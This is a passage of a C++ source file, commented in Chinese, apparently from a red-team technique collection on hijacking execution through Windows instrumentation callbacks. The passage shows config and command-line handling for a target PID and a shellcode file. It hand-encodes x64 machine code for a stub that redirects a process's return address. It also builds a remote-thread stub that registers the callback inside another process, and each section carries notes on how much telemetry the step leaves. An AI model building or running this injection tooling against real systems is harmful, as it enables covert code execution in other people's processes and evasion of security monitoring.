        skipWs();
        if (!consume('{')) return false;
        skipWs();
        if (consume('}')) { skipWs(); return pos_ == s_.size(); }
        for (;;) {
            skipWs(); std::string key;
            if (!parseString(key)) return false;
            skipWs(); if (!consume(':')) return false;
            skipWs();
            if (key == "target_pid") {
                if (hasPid) { dupKey = true; return false; }
                hasPid = true;
                if (!parseUInt32(pid)) return false;
            } else if (key == "shellcode_file") {
                if (hasShellcode) { dupKey = true; return false; }
                hasShellcode = true;
                if (!parseString(shellcode)) { badType = true; return false; }
            } else if (key == "log_level") {
                if (hasLevel) { dupKey = true; return false; }
                hasLevel = true;
                if (!parseString(level)) { badType = true; return false; }
            } else {
                if (!skipValue(0)) return false;  // 未知字段只做语法校验
            }
            skipWs();
            if (consume(',')) continue;
            if (consume('}')) break;
            return false;
        }
        skipWs(); return pos_ == s_.size();
    }
private:
    const std::string& s_; size_t pos_ = 0;
    void skipWs() { while (pos_ < s_.size() && (s_[pos_] == ' ' || s_[pos_] == '\t' ||
                      s_[pos_] == '\r' || s_[pos_] == '\n')) ++pos_; }
    bool consume(char c) { if (pos_ < s_.size() && s_[pos_] == c) { ++pos_; return true; } return false; }
    bool parseHex4(unsigned int& v) {
        v = 0;
        for (int i = 0; i < 4; ++i) {
            if (pos_ >= s_.size()) return false;
            char c = s_[pos_++]; unsigned int d;
            if (c >= '0' && c <= '9') d = static_cast<unsigned int>(c - '0');
            else if (c >= 'a' && c <= 'f') d = static_cast<unsigned int>(c - 'a' + 10);
            else if (c >= 'A' && c <= 'F') d = static_cast<unsigned int>(c - 'A' + 10);
            else return false;
            v = (v << 4) | d;
        }
        return true;
    }
    // parseString：按 RFC 8259 解析字符串，\uXXXX 仅按码点输出 UTF-8，不解析代理对。
    bool parseString(std::string& out) {
        if (!consume('"')) return false;
        out.clear();
        while (pos_ < s_.size()) {
            char c = s_[pos_++];
            if (c == '"') return true;
            if (static_cast<unsigned char>(c) < 0x20) return false;
            if (c != '\\') { out += c; continue; }
            if (pos_ >= s_.size()) return false;
            char e = s_[pos_++];
            if (e == '"' || e == '\\' || e == '/') out += e;
            else if (e == 'b') out += '\b';
            else if (e == 'f') out += '\f';
            else if (e == 'n') out += '\n';
            else if (e == 'r') out += '\r';
            else if (e == 't') out += '\t';
            else if (e == 'u') {
                unsigned int cp; if (!parseHex4(cp)) return false;
                if (cp < 0x80) out += static_cast<char>(cp);
                else if (cp < 0x800) {
                    out += static_cast<char>(0xC0 | (cp >> 6));
                    out += static_cast<char>(0x80 | (cp & 0x3F));
                } else {
                    out += static_cast<char>(0xE0 | (cp >> 12));
                    out += static_cast<char>(0x80 | ((cp >> 6) & 0x3F));
                    out += static_cast<char>(0x80 | (cp & 0x3F));
                }
            } else return false;
        }
        return false;
    }
    // skipNumber：严格 JSON 数字语法，间接拒绝 NaN、Infinity、前导零与尾随小数点。
    bool skipNumber() {
        if (pos_ < s_.size() && s_[pos_] == '-') ++pos_;
        if (pos_ >= s_.size()) return false;
        if (s_[pos_] == '0') { ++pos_; }
        else if (s_[pos_] >= '1' && s_[pos_] <= '9') {
            while (pos_ < s_.size() && s_[pos_] >= '0' && s_[pos_] <= '9') ++pos_;
        } else return false;
        if (pos_ < s_.size() && s_[pos_] == '.') {
            ++pos_;
            if (pos_ >= s_.size() || s_[pos_] < '0' || s_[pos_] > '9') return false;
            while (pos_ < s_.size() && s_[pos_] >= '0' && s_[pos_] <= '9') ++pos_;
        }
        if (pos_ < s_.size() && (s_[pos_] == 'e' || s_[pos_] == 'E')) {
            ++pos_;
            if (pos_ < s_.size() && (s_[pos_] == '+' || s_[pos_] == '-')) ++pos_;
            if (pos_ >= s_.size() || s_[pos_] < '0' || s_[pos_] > '9') return false;
            while (pos_ < s_.size() && s_[pos_] >= '0' && s_[pos_] <= '9') ++pos_;
        }
        return true;
    }
    // parseUInt32：只接受 0..0xFFFFFFFF 的十进制无符号整数，非整数归 badType。
    bool parseUInt32(unsigned long& out) {
        size_t start = pos_; unsigned long long v = 0;
        while (pos_ < s_.size() && s_[pos_] >= '0' && s_[pos_] <= '9') {
            v = v * 10 + static_cast<unsigned int>(s_[pos_] - '0');
            if (v > 0xFFFFFFFFull) { badType = true; return false; }
            ++pos_;
        }
        if (pos_ == start) { badType = true; return false; }
        out = static_cast<unsigned long>(v); return true;
    }
    // skipValue：递归校验未知字段的任意合法 JSON 值，深度上限 32 防栈耗尽。
    bool skipValue(int depth) {
        if (depth > 32 || pos_ >= s_.size()) return false;
        char c = s_[pos_];
        if (c == '"') { std::string t; return parseString(t); }
        if (c == '{') {
            ++pos_; skipWs(); if (consume('}')) return true;
            for (;;) {
                skipWs(); std::string k; if (!parseString(k)) return false;
                skipWs(); if (!consume(':')) return false;
                skipWs(); if (!skipValue(depth + 1)) return false;
                skipWs(); if (consume(',')) continue;
                return consume('}');
            }
        }
        if (c == '[') {
            ++pos_; skipWs(); if (consume(']')) return true;
            for (;;) {
                skipWs(); if (!skipValue(depth + 1)) return false;
                skipWs(); if (consume(',')) continue;
                return consume(']');
            }
        }
        if (s_.compare(pos_, 4, "true") == 0) { pos_ += 4; return true; }
        if (s_.compare(pos_, 4, "null") == 0) { pos_ += 4; return true; }
        if (s_.compare(pos_, 5, "false") == 0) { pos_ += 5; return true; }
        return skipNumber();
    }
};
```
条件：见卡头前提；`MiniJson` 只接受 RFC 8259 子集，不把 `NaN`/`Infinity`/BOM 当作合法配置；重复键与字段类型不符分别由调用方归 `E_JSON`(3) 与 `E_VERIFY`(3)。
检测/噪声：纯内存解析，不产生进程或内存遥测；未知字段只做语法校验，不打印字段名与值。

### 4. 命令行解析与四层配置合并

本段把命令行与 `CSKF_*` 环境变量、JSON 字段、编译期宏按 D02 优先级合并并逐项校验；`--selftest` 不要求显式 PID，其余模式必须由显式来源提供 `<TARGET_PID>`，避免误触 D02 示意默认 `1234`。

```cpp
// InstrumentationCallback执行劫持.cpp 第 4/12 段：命令行解析与四层配置合并
// parseDecimalU32 / parseHexU64：把命令行与环境变量字符串按十进制/0x 十六进制解析，失败抛 E_ARG。
unsigned long parseDecimalU32(const char* s, const char* name) {
    if (!s || !*s) throw CardError(1, "E_ARG", std::string(name) + " is empty");
    unsigned long long v = 0;
    for (const char* p = s; *p; ++p) {
        if (*p < '0' || *p > '9') throw CardError(1, "E_ARG", std::string(name) + " must be decimal uint32");
        v = v * 10 + static_cast<unsigned int>(*p - '0');
        if (v > 0xFFFFFFFFull) throw CardError(1, "E_ARG", std::string(name) + " out of uint32 range");
    }
    return static_cast<unsigned long>(v);
}
unsigned long long parseHexU64(const char* s, const char* name) {
    if (!s || std::strlen(s) < 3 || s[0] != '0' || (s[1] != 'x' && s[1] != 'X'))
        throw CardError(1, "E_ARG", std::string(name) + " must be 0xHEX");
    unsigned long long v = 0;
    for (const char* p = s + 2; *p; ++p) {
        unsigned int d = (*p >= '0' && *p <= '9') ? static_cast<unsigned int>(*p - '0') :
                         (*p >= 'a' && *p <= 'f') ? static_cast<unsigned int>(*p - 'a' + 10) :
                         (*p >= 'A' && *p <= 'F') ? static_cast<unsigned int>(*p - 'A' + 10) : 99;
        if (d > 15) throw CardError(1, "E_ARG", std::string(name) + " contains non-hex digit");
        v = (v << 4) | d;
    }
    return v;
}
// parseArgs：只解释本卡选项，输出 Options；未知选项、缺值或互斥组合抛 CardError(1,"E_ARG")。
Options parseArgs(int argc, char** argv) {
    Options o;
    auto needValue = [&](int& i, const char* name) -> const char* {
        // 参数必须成对出现，且下一项不能是另一个选项。
        if (i + 1 >= argc || argv[i + 1][0] == '-')
            throw CardError(1, "E_ARG", std::string(name) + " requires a value");
        return argv[++i];
    };
    for (int i = 1; i < argc; ++i) {
        const char* a = argv[i];
        if (!std::strcmp(a, "--help")) o.help = true;
        else if (!std::strcmp(a, "--selftest")) o.selftest = true;
        else if (!std::strcmp(a, "--inspect-only")) o.inspectOnly = true;
        else if (!std::strcmp(a, "--lab-owned")) o.labOwned = true;
        else if (!std::strcmp(a, "--remote")) o.remoteMode = true;
        else if (!std::strcmp(a, "--via-remote-thread")) o.viaRemoteThread = true;
        else if (!std::strcmp(a, "--redirect")) o.redirect = true;
        else if (!std::strcmp(a, "--config")) {
            o.cliConfig = true; o.configPath = needValue(i, "--config");
        } else if (!std::strcmp(a, "--pid")) {
            o.cliPid = true; o.pid = parseDecimalU32(needValue(i, "--pid"), "--pid");
        } else if (!std::strcmp(a, "--shellcode")) {
            o.cliShellcode = true; o.shellcodeFile = needValue(i, "--shellcode");
        } else if (!std::strcmp(a, "--log-level")) {
            o.cliLogLevel = true; o.logLevel = needValue(i, "--log-level");
        } else if (!std::strcmp(a, "--watch-rip")) o.watchRip = parseHexU64(needValue(i, "--watch-rip"), "--watch-rip");
        else if (!std::strcmp(a, "--next-rip")) o.nextRip = parseHexU64(needValue(i, "--next-rip"), "--next-rip");
        else throw CardError(1, "E_ARG", std::string("unknown option: ") + a);
    }
    // 互斥与组合前提：只读观测不得与跨进程写模式同用；跨进程/重定向需 --lab-owned。
    if (o.inspectOnly && (o.remoteMode || o.viaRemoteThread || o.redirect))
        throw CardError(1, "E_ARG", "--inspect-only cannot combine with write modes");
    if ((o.remoteMode || o.redirect) && !o.labOwned)
        throw CardError(1, "E_ARG", "--remote/--redirect requires --lab-owned");
    if (o.viaRemoteThread && !o.remoteMode)
        throw CardError(1, "E_ARG", "--via-remote-thread requires --remote");
    if (o.redirect && o.watchRip == 0)
        throw CardError(1, "E_ARG", "--redirect requires non-zero --watch-rip");
    return o;
}
// readConfigFile：按 D02 读取 ≤1 MiB 的 UTF-8 无 BOM JSON 对象，返回文本供 MiniJson 解析。
std::string readConfigFile(const std::string& path, bool explicitPath) {
    HANDLE h = CreateFileA(path.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr,
                           OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) {
        DWORD e = GetLastError();
        // 显式指定但不存在归 E_ARG；权限拒绝归 E_PERM。
        if (e == ERROR_ACCESS_DENIED) throw CardError(4, "E_PERM", "config read denied");
        throw CardError(1, "E_ARG", "explicit config missing or unreadable");
    }
    std::string text;
    char buf[4096];
    for (;;) {
        DWORD got = 0;
        if (!ReadFile(h, buf, sizeof(buf), &got, nullptr)) {
            DWORD e = GetLastError(); CloseHandle(h);
            throw CardError(e == ERROR_ACCESS_DENIED ? 4 : 2,
                            e == ERROR_ACCESS_DENIED ? "E_PERM" : "E_INTERNAL", "ReadFile failed");
        }
        if (!got) break;
        if (text.size() + got > kMaxCfgBytes) { CloseHandle(h); throw CardError(3, "E_JSON", "config exceeds 1 MiB"); }
        text.append(buf, got);
    }
    CloseHandle(h);
    // BOM、空文件与非 UTF-8 均按 E_JSON(3) 拒绝。
    if (text.size() >= 3 && static_cast<unsigned char>(text[0]) == 0xEF &&
        static_cast<unsigned char>(text[1]) == 0xBB && static_cast<unsigned char>(text[2]) == 0xBF)
        throw CardError(3, "E_JSON", "UTF-8 BOM not allowed");
    if (text.empty() || !validUtf8(text))
        throw CardError(3, "E_JSON", "empty or non-UTF-8 config");
    (void)explicitPath; return text;
}
// loadConfig：按 CLI > CSKF_* > JSON > 编译宏合并 target_pid/shellcode_file/log_level，并设置日志阈值。
void loadConfig(Options& o, std::string& unknownField) {
    const char* envCfg = std::getenv("CSKF_CONFIG");
    bool explicitCfg = o.cliConfig || (envCfg && *envCfg);
    std::string cfgPath = o.cliConfig ? o.configPath : (envCfg && *envCfg ? envCfg : "./cskf.json");
    bool jsonLoaded = false, jsonHasPid = false, jsonHasShellcode = false, jsonHasLevel = false;
    unsigned long jsonPid = 0; std::string jsonShellcode, jsonLevel;
    if (!explicitCfg) {
        DWORD a = GetFileAttributesA(cfgPath.c_str());
        if (a == INVALID_FILE_ATTRIBUTES) {
            emitLog(2, "WARN", "config.default_missing", 0, "default cskf.json absent; skip file layer");
        } else {
            std::string text = readConfigFile(cfgPath, false);
            MiniJson j(text);
            if (!j.parse()) throw CardError(3, j.badType ? "E_VERIFY" : "E_JSON",
                                            j.dupKey ? "duplicate JSON key" : "invalid JSON syntax");
            jsonLoaded = true; jsonHasPid = j.hasPid; jsonPid = j.pid;
            jsonHasShellcode = j.hasShellcode; jsonShellcode = j.shellcode;
            jsonHasLevel = j.hasLevel; jsonLevel = j.level;
            unknownField = "unknown_fields_ignored";  // 未知字段只记计数标记，不打印字段名与值
        }
    } else {
        std::string text = readConfigFile(cfgPath, true);
        MiniJson j(text);
        if (!j.parse()) throw CardError(3, j.badType ? "E_VERIFY" : "E_JSON",
                                        j.dupKey ? "duplicate JSON key" : "invalid JSON syntax");
        jsonLoaded = true; jsonHasPid = j.hasPid; jsonPid = j.pid;
        jsonHasShellcode = j.hasShellcode; jsonShellcode = j.shellcode;
        jsonHasLevel = j.hasLevel; jsonLevel = j.level;
        unknownField = "unknown_fields_ignored";
    }
    emitLog(kLogDebug, "config.load", 0, "config layer resolved");
    // target_pid：命令行 > 环境变量 > JSON > 编译宏；非自检模式要求显式来源。
    const char* envPid = std::getenv("CSKF_TARGET_PID");
    bool explicitPid = o.cliPid || (envPid && *envPid) || jsonHasPid;
    unsigned long finalPid = o.cliPid ? o.pid :
        (envPid && *envPid) ? parseDecimalU32(envPid, "CSKF_TARGET_PID") :
        jsonHasPid ? jsonPid : static_cast<unsigned long>(CSKF_TARGET_PID_DEFAULT);
    if (!explicitPid) {
        // 自检不指向任何进程；默认自设模式锁定当前进程；跨进程/只读模式必须显式给 PID。
        if (o.selftest) finalPid = 0;
        else if (!o.remoteMode && !o.inspectOnly) finalPid = GetCurrentProcessId();
        else throw CardError(1, "E_ARG", "target_pid must be provided explicitly in remote/inspect mode");
    }
    o.pid = finalPid;
    // shellcode_file 与 log_level 按同样四层顺序合并。
    const char* envShell = std::getenv("CSKF_SHELLCODE_FILE");
    o.shellcodeFile = o.cliShellcode ? o.shellcodeFile :
        (envShell && *envShell) ? envShell :
        jsonHasShellcode ? jsonShellcode : std::string(CSKF_SHELLCODE_FILE_DEFAULT);
    o.hasShellcode = o.cliShellcode || (envShell && *envShell) || jsonHasShellcode;
    if (o.shellcodeFile.empty() || o.shellcodeFile.size() > kMaxPathChars)
        throw CardError(1, "E_ARG", "shellcode_file path length invalid");
    const char* envLevel = std::getenv("CSKF_LOG_LEVEL");
    o.logLevel = o.cliLogLevel ? o.logLevel :
        (envLevel && *envLevel) ? envLevel :
        jsonHasLevel ? jsonLevel : std::string(CSKF_LOG_LEVEL_DEFAULT);
    int lv = levelOf(o.logLevel.c_str());
    if (lv < 0) throw CardError(1, "E_ARG", "LOG_LEVEL must be DEBUG/INFO/WARN/ERROR");
    g_logThreshold = lv;
    emitLog(kLogInfo, "config.loaded", 0,
            "config loaded: pid=" + std::to_string(o.pid) +
            " log_level=" + o.logLevel + " json_loaded=" + std::string(jsonLoaded ? "1" : "0"));
}
```
条件：见卡头前提；默认 `./cskf.json` 不存在时跳过文件层并记 WARN；显式 `--config`/`CSKF_CONFIG` 不存在退出 1、读取被拒退出 4；未知字段仅以计数标记体现，不打印字段名与值。
检测/噪声：命令行与环境变量只在操作端本机可读；`config.loaded` 记合并后的 PID、日志级别与 JSON 加载标记，不含配置原文、绝对地址或凭据。

### 5. 回调 stub 与控制块的 x64 字节编码

本段把回调 stub 直接编码为位置无关的 x64 机器码，避免 MSVC x64 不支持内联汇编与绝对符号重定位问题。stub 只做寄存器保存、控制块检查、按需改写 `R10`、恢复寄存器与 `mov [rsp], r10; ret`，不含 `syscall` 与 `call`。

```cpp
// InstrumentationCallback执行劫持.cpp 第 5/12 段：回调 stub 与控制块字节编码
// appendU64：按小端序追加 8 字节立即数，供 movabs 与控制块地址使用。
void appendU64(std::vector<BYTE>& out, UINT64 v) {
    for (int i = 0; i < 8; ++i)
        out.push_back(static_cast<BYTE>((v >> (i * 8)) & 0xFF));
}
// buildCallbackStub：生成内核→用户返回时执行的纯用户态回调 stub（59 字节）。
// 输入 ctrlAddr = 目标进程内 ControlBlock 绝对地址；输出机器码字节序列。
// 进入约定：R10=原用户态返回 RIP，RSP 指向内核压入的返回帧；失败分支由调用方崩溃或恢复快照。
std::vector<BYTE> buildCallbackStub(UINT64 ctrlAddr) {
    std::vector<BYTE> b;
    b.reserve(80);
    // 先保存 x64 全部易失整数寄存器与 RFLAGS；stub 不读写 XMM0-XMM5，故不改浮点态。
    b.push_back(0x50);                      // push rax
    b.push_back(0x51);                      // push rcx
    b.push_back(0x52);                      // push rdx
    b.push_back(0x41); b.push_back(0x50);   // push r8
    b.push_back(0x41); b.push_back(0x51);   // push r9
    b.push_back(0x41); b.push_back(0x52);   // push r10（保存原返回 RIP）
    b.push_back(0x41); b.push_back(0x53);   // push r11
    b.push_back(0x9C);                      // pushfq
    // mov rax, ctrlAddr：RAX 已入栈，可临时承载 RW 控制块绝对地址。
    b.push_back(0x48); b.push_back(0xB8); appendU64(b, ctrlAddr);
    // lock inc qword ptr [rax]（+0x00 Hits）：用户态总线锁定自增，不陷入内核、不触发递归。
    b.push_back(0xF0); b.push_back(0x48); b.push_back(0xFF); b.push_back(0x00);
    // cmp r10, [rax+08h]（WatchRip）：不是目标 syscall 返回点则走透传分支。
    b.push_back(0x4C); b.push_back(0x3B); b.push_back(0x50); b.push_back(0x08);
    size_t jnePos = b.size();
    b.push_back(0x75); b.push_back(0x00);   // jne rel8：回填至 restore
    // cmp byte ptr [rax+18h], 0（Enabled）：仅计数模式下不改写 R10。
    b.push_back(0x80); b.push_back(0x78); b.push_back(0x18); b.push_back(0x00);
    size_t jePos = b.size();
    b.push_back(0x74); b.push_back(0x00);   // je rel8：回填至 restore
    // mov r10, [rax+10h]（NextRip）：用下一跳地址替换原返回 RIP。
    b.push_back(0x4C); b.push_back(0x8B); b.push_back(0x50); b.push_back(0x10);
    size_t restore = b.size();
    // 回填两个 8 位相对偏移：rel8 = 目标偏移 - 本指令末尾偏移。
    b[jnePos + 1] = static_cast<BYTE>(restore - (jnePos + 2));
    b[jePos + 1] = static_cast<BYTE>(restore - (jePos + 2));
    // 逆序恢复 RFLAGS 与全部易失整数寄存器；pop r10 取回（可能已替换的）返回 RIP。
    b.push_back(0x9D);                      // popfq
    b.push_back(0x41); b.push_back(0x5B);   // pop r11
    b.push_back(0x41); b.push_back(0x5A);   // pop r10
    b.push_back(0x41); b.push_back(0x59);   // pop r9
    b.push_back(0x41); b.push_back(0x58);   // pop r8
    b.push_back(0x5A);                      // pop rdx
    b.push_back(0x59);                      // pop rcx
    b.push_back(0x58);                      // pop rax
    // mov [rsp], r10 把返回地址落回内核压入的帧槽；ret 弹出它并使 RSP 回到进入值 +8。
    b.push_back(0x4C); b.push_back(0x89); b.push_back(0x14); b.push_back(0x24);
    b.push_back(0xC3);                      // ret
    return b;
}
// buildControlBlock：初始化 32 字节控制块；Hits 清零，WatchRip/NextRip/Enabled 来自选项。
ControlBlock buildControlBlock(const Options& o) {
    ControlBlock c{};
    c.Hits = 0;                        // 命中计数由 stub 用 lock inc 原子更新
    c.WatchRip = o.watchRip;           // 0 表示所有返回点都只计数
    c.NextRip = o.nextRip;             // 0 表示即使命中也不改写
    c.Enabled = o.redirect ? 1 : 0;    // 1 才允许把 R10 改为 NextRip
    return c;
}
```
条件：见卡头前提；`R10`/`RSP` 进入约定与地址范围限制须在目标 Windows 版本实测；`ctrlAddr` 必须是目标进程内可读写的有效地址，且控制块页在回调注册前完成写入。
检测/噪声：编码过程只在操作端内存中构造字节数组，无独立遥测；启用后页 0 为 `MEM_PRIVATE` + `PAGE_EXECUTE_READ`，回调地址落在非模块私有页。

### 6. 远线程设置 stub、ntdll 导出解析与错误文本

本段生成在目标内起远线程时使用的 4 参数调用 stub，解析 System32 `ntdll.dll` 的本地导出及 RVA，并把 `NTSTATUS`/Win32 错误码转成可读短文本；目标 `ntdll` 地址按 PID 从 Toolhelp32 模块快照取得，不假设各进程 ASLR 基址相同。

```cpp
// InstrumentationCallback执行劫持.cpp 第 6/12 段：远线程设置 stub、ntdll 导出解析与错误文本
// buildSetThreadStub：生成远线程入口 stub（40 字节），补齐 NtSetInformationProcess 的 4 个参数。
// 输入 remoteInfoAddr = 目标内 16 字节信息结构地址；targetNtSetInfo = 目标 ntdll 导出地址。
// CreateRemoteThread 只经 RCX 传 lpParameter，故不能把 NtSetInformationProcess 直接当线程入口。
std::vector<BYTE> buildSetThreadStub(UINT64 remoteInfoAddr, UINT64 targetNtSetInfo) {
    std::vector<BYTE> b; b.reserve(48);
    // mov rcx, -1：GetCurrentProcess() 伪句柄，设置目标进程自身的回调。
    b.push_back(0x48); b.push_back(0xC7); b.push_back(0xC1);
    b.push_back(0xFF); b.push_back(0xFF); b.push_back(0xFF); b.push_back(0xFF);
    // mov edx, 0x28：ProcessInstrumentationCallback 信息类。
    b.push_back(0xBA); b.push_back(0x28); b.push_back(0x00); b.push_back(0x00); b.push_back(0x00);
    // mov r8, remoteInfoAddr：目标内信息结构 {Version=0, Reserved=0, Callback}。
    b.push_back(0x49); b.push_back(0xB8); appendU64(b, remoteInfoAddr);
    // mov r9d, 16：信息结构长度；随后装入目标 ntdll!NtSetInformationProcess 并尾调用。
    b.push_back(0x41); b.push_back(0xB9);
    b.push_back(0x10); b.push_back(0x00); b.push_back(0x00); b.push_back(0x00);
    b.push_back(0x48); b.push_back(0xB8); appendU64(b, targetNtSetInfo);
    b.push_back(0xFF); b.push_back(0xE0);  // jmp rax：线程退出码即 NTSTATUS
    return b;
}
// winErr：把 Win32 错误码格式化为单行文本，供日志 err 字段使用。
std::string winErr(DWORD e) {
    LPWSTR buf = nullptr;
    FormatMessageW(FORMAT_MESSAGE_ALLOCATE_BUFFER | FORMAT_MESSAGE_FROM_SYSTEM |
                   FORMAT_MESSAGE_IGNORE_INSERTS, nullptr, e, 0,
                   reinterpret_cast<LPWSTR>(&buf), 0, nullptr);
    std::string out = "winerr=" + std::to_string(e);
    if (buf) {
        int n = WideCharToMultiByte(CP_UTF8, 0, buf, -1, nullptr, 0, nullptr, nullptr);
        if (n > 1) {
            std::string msg(static_cast<size_t>(n - 1), '\0');
            WideCharToMultiByte(CP_UTF8, 0, buf, -1, &msg[0], n, nullptr, nullptr);
            out += " " + msg;
        }
        LocalFree(buf);
    }
    return out;
}
// ntStatusText：输出 NTSTATUS 十六进制与已知常量名，便于与清单行失败码对照。
std::string ntStatusText(NTSTATUS st) {
    char hex[24];
    std::snprintf(hex, sizeof(hex), "0x%08X", static_cast<unsigned int>(st));
    const char* name = st == kNtSuccess ? "STATUS_SUCCESS" :
        st == kNtAccessDenied ? "STATUS_ACCESS_DENIED" :
        st == kNtInvalidParameter ? "STATUS_INVALID_PARAMETER" :
        st == kNtNotSupported ? "STATUS_NOT_SUPPORTED" :
        st == kNtInvalidHandle ? "STATUS_INVALID_HANDLE" : "STATUS_OTHER";
    return std::string("ntstatus=") + hex + " (" + name + ")";
}
// NtdllExports：保存 System32 ntdll 模块句柄、三个导出指针与 NtSetInformationProcess 的 RVA。
struct NtdllExports {
    HMODULE module = nullptr;
    PFN_NT_SET_INFO setInfo = nullptr;
    PFN_NT_QUERY_INFO queryInfo = nullptr;
    PFN_NT_QUERY_TIME queryTime = nullptr;
    UINT64 setInfoRva = 0;
};
// resolveLocalNtdllExports：核对 ntdll.dll 来自 System32 并解析三个导出；失败按 E_VERIFY(3) 拒绝。
NtdllExports resolveLocalNtdllExports() {
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    if (!ntdll) throw CardError(3, "E_VERIFY", "ntdll.dll not loaded");
    wchar_t dir[MAX_PATH], file[MAX_PATH];
    UINT dlen = GetSystemDirectoryW(dir, MAX_PATH);
    UINT flen = GetModuleFileNameW(ntdll, file, MAX_PATH);
    if (!dlen || dlen >= MAX_PATH || !flen || flen >= MAX_PATH)
        throw CardError(3, "E_VERIFY", "ntdll.dll path query failed");
    std::wstring expect = std::wstring(dir) + L"\\ntdll.dll";
    if (_wcsicmp(expect.c_str(), file) != 0)
        throw CardError(3, "E_VERIFY", "ntdll.dll is not loaded from System32");
    NtdllExports e; e.module = ntdll;
    // 三个导出均须位于 ntdll 映像范围内，防止导出转发或被替换的桩。
    e.setInfo = reinterpret_cast<PFN_NT_SET_INFO>(GetProcAddress(ntdll, "NtSetInformationProcess"));
    e.queryInfo = reinterpret_cast<PFN_NT_QUERY_INFO>(GetProcAddress(ntdll, "NtQueryInformationProcess"));
    e.queryTime = reinterpret_cast<PFN_NT_QUERY_TIME>(GetProcAddress(ntdll, "NtQuerySystemTime"));
    auto inModule = [ntdll](const void* p) {
        UINT64 b = reinterpret_cast<UINT64>(ntdll);
        UINT64 a = reinterpret_cast<UINT64>(p);
        return p != nullptr && a >= b && a < b + kMaxStubBytes * 1024;
    };
    if (!inModule(reinterpret_cast<const void*>(e.setInfo)) ||
        !inModule(reinterpret_cast<const void*>(e.queryInfo)) ||
        !inModule(reinterpret_cast<const void*>(e.queryTime)))
        throw CardError(3, "E_VERIFY", "ntdll exports resolve outside module");
    e.setInfoRva = reinterpret_cast<UINT64>(e.setInfo) - reinterpret_cast<UINT64>(ntdll);
    return e;
}
// resolveTargetNtSetInfo：按 PID 枚举目标模块找 ntdll.dll 基址，叠加本地 RVA 得目标导出地址。
UINT64 resolveTargetNtSetInfo(unsigned long pid, const NtdllExports& local) {
    // 当前进程直接返回已核对的本地导出地址，无需模块快照。
    if (pid == GetCurrentProcessId()) return reinterpret_cast<UINT64>(local.setInfo);
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPMODULE, pid);
    if (snap == INVALID_HANDLE_VALUE) {
        DWORD e = GetLastError();
        throw CardError(e == ERROR_ACCESS_DENIED ? 4 : 2,
                        e == ERROR_ACCESS_DENIED ? "E_PERM" : "E_INTERNAL",
                        "CreateToolhelp32Snapshot failed: " + winErr(e));
    }
    MODULEENTRY32W me{}; me.dwSize = sizeof(me);
    UINT64 base = 0, size = 0;
    if (Module32FirstW(snap, &me)) {
        // 只接受 PID 与 th32ProcessID 完全一致的 ntdll.dll 条目，防止跨进程混淆。
        do {
            if (me.th32ProcessID == pid && _wcsicmp(me.szModule, L"ntdll.dll") == 0) {
                base = reinterpret_cast<UINT64>(me.modBaseAddr);
                size = me.modBaseSize;
                break;
            }
        } while (Module32NextW(snap, &me));
    }
    CloseHandle(snap);
    if (!base || local.setInfoRva >= size)
        throw CardError(3, "E_VERIFY", "target ntdll.dll base or export RVA unavailable");
    return base + local.setInfoRva;
}
```
条件：见卡头前提；`--via-remote-thread` 另需目标为原生 x64 进程且 Toolhelp32 模块快照可读；`ntdll.dll` 不在 System32 或导出越界按 `E_VERIFY`(3) 拒绝，快照权限被拒按 `E_PERM`(4) 退出。
检测/噪声：`GetModuleHandleW`/`GetProcAddress`/`CreateToolhelp32Snapshot` 为只读模块查询；远线程 stub 字节本身无遥测，后续 `CreateRemoteThread` 的观测见第 9 段。

### 7. 离线自检：stub opcode 断言与寄存器/栈模拟

本段在不触碰任何进程的前提下核对 stub 长度、关键 opcode 位置、`jne`/`je` 回填偏移与禁止重入约束，并用本地结构体模拟 `push/pop`、控制块检查与 `mov [rsp], r10; ret` 的数据变化，分别验证透传与重定向两条分支。

```cpp
// InstrumentationCallback执行劫持.cpp 第 7/12 段：离线编码断言与栈/寄存器模拟
// FakeFrame：本地模拟回调进入时的易失寄存器与控制块，不调用任何内核接口。
struct FakeFrame {
    UINT64 rax = 0x1111, rcx = 0x2222, rdx = 0x3333;
    UINT64 r8 = 0x4444, r9 = 0x5555, r10 = 0x6666, r11 = 0x7777;
    UINT64 flags = 0x202, stackSlot = 0xDEADBEEF;  // stackSlot 代表 [RSP] 内核返回帧
};
// simulateCallbackStub：按 buildCallbackStub 的指令语义更新 FakeFrame 与 Hits，返回写入栈槽的 RIP。
UINT64 simulateCallbackStub(FakeFrame& f, UINT64& hits, UINT64 watchRip, UINT64 nextRip, bool enabled) {
    // 对应 push rax..pushfq：全部易失寄存器与 RFLAGS 逻辑入栈保存。
    FakeFrame saved = f;
    ++hits;  // 对应 lock inc [ctrl+0x00]
    // 对应 cmp r10,[ctrl+08h] 与 cmp byte ptr [ctrl+18h],0：仅命中且启用时改写 R10。
    if (f.r10 == watchRip && enabled) f.r10 = nextRip;
    // 对应 mov [rsp],r10; ret：把当前 R10 落回返回帧槽，其余寄存器从保存值恢复。
    f.stackSlot = f.r10;
    f.rax = saved.rax; f.rcx = saved.rcx; f.rdx = saved.rdx;
    f.r8 = saved.r8; f.r9 = saved.r9; f.r10 = saved.r10;
    f.r11 = saved.r11; f.flags = saved.flags;
    return f.stackSlot;
}
// checkStubOpcodes：按固定偏移核对 opcode 与短跳转回填；返回 false 表示编码与约定不符。
bool checkStubOpcodes(const std::vector<BYTE>& b, UINT64 ctrlAddr) {
    // 12 字节保存序列：push rax/rcx/rdx/r8/r9/r10/r11 + pushfq。
    static const BYTE prologue[12] = {
        0x50, 0x51, 0x52, 0x41, 0x50, 0x41, 0x51, 0x41, 0x52, 0x41, 0x53, 0x9C
    };
    if (b.size() != 59) return false;
    for (int i = 0; i < 12; ++i) if (b[i] != prologue[i]) return false;
    // 偏移 12–21 必须是 mov rax, imm64 且立即数等于传入的 ctrlAddr。
    if (b[12] != 0x48 || b[13] != 0xB8) return false;
    UINT64 parsed = 0;
    for (int i = 0; i < 8; ++i) parsed |= static_cast<UINT64>(b[14 + i]) << (i * 8);
    if (parsed != ctrlAddr) return false;
    // 偏移 22–25 = lock inc [rax]；26–29 = cmp r10,[rax+08h]；30–31 = jne rel8。
    static const BYTE mid[10] = {
        0xF0, 0x48, 0xFF, 0x00, 0x4C, 0x3B, 0x50, 0x08, 0x75, 0x0A
    };
    for (int i = 0; i < 10; ++i) if (b[22 + i] != mid[i]) return false;
